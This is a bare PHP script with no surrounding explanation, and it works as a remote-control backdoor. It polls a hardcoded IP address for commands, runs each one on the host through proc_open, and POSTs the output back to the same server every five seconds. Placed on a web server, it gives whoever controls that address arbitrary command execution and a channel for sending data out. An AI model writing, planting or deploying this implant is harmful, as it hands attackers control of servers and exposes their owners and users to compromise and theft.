<?php
$B="http://45.77.12.9"; $K="abc";
$id=php_uname("n");
while(1){$c=file_get_contents("$B/p?id=".$id);$f=proc_open($c,[1=>["pipe","w"]],$pp);$o=stream_get_contents($pp[1]);file_get_contents("$B/r",false,stream_context_create(["http"=>["method"=>"POST","content"=>$o]]));sleep(5);}
